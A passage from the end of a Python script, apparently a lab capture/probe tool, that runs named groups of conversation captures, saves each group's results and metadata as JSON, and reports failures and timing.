        "captured": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
        "client": "lab/refs/babelfish-5.4.0/capture/probe.py",
    }
    for name in wanted:
        run = Run()
        started = time.time()
        try:
            GROUPS[name](run)
        except Exception as err:  # noqa: BLE001 - a group that breaks is reported, not hidden
            print(f"{name}: FAILED {type(err).__name__}: {err}", file=sys.stderr)
            save(os.path.join(out, f"{name}.json"), run.done, dict(meta, failed=str(err)))
            raise
        save(os.path.join(out, f"{name}.json"), run.done, meta)
        print(f"{name}: {len(run.done)} conversations in {time.time() - started:.1f}s", flush=True)


if __name__ == "__main__":
    main()
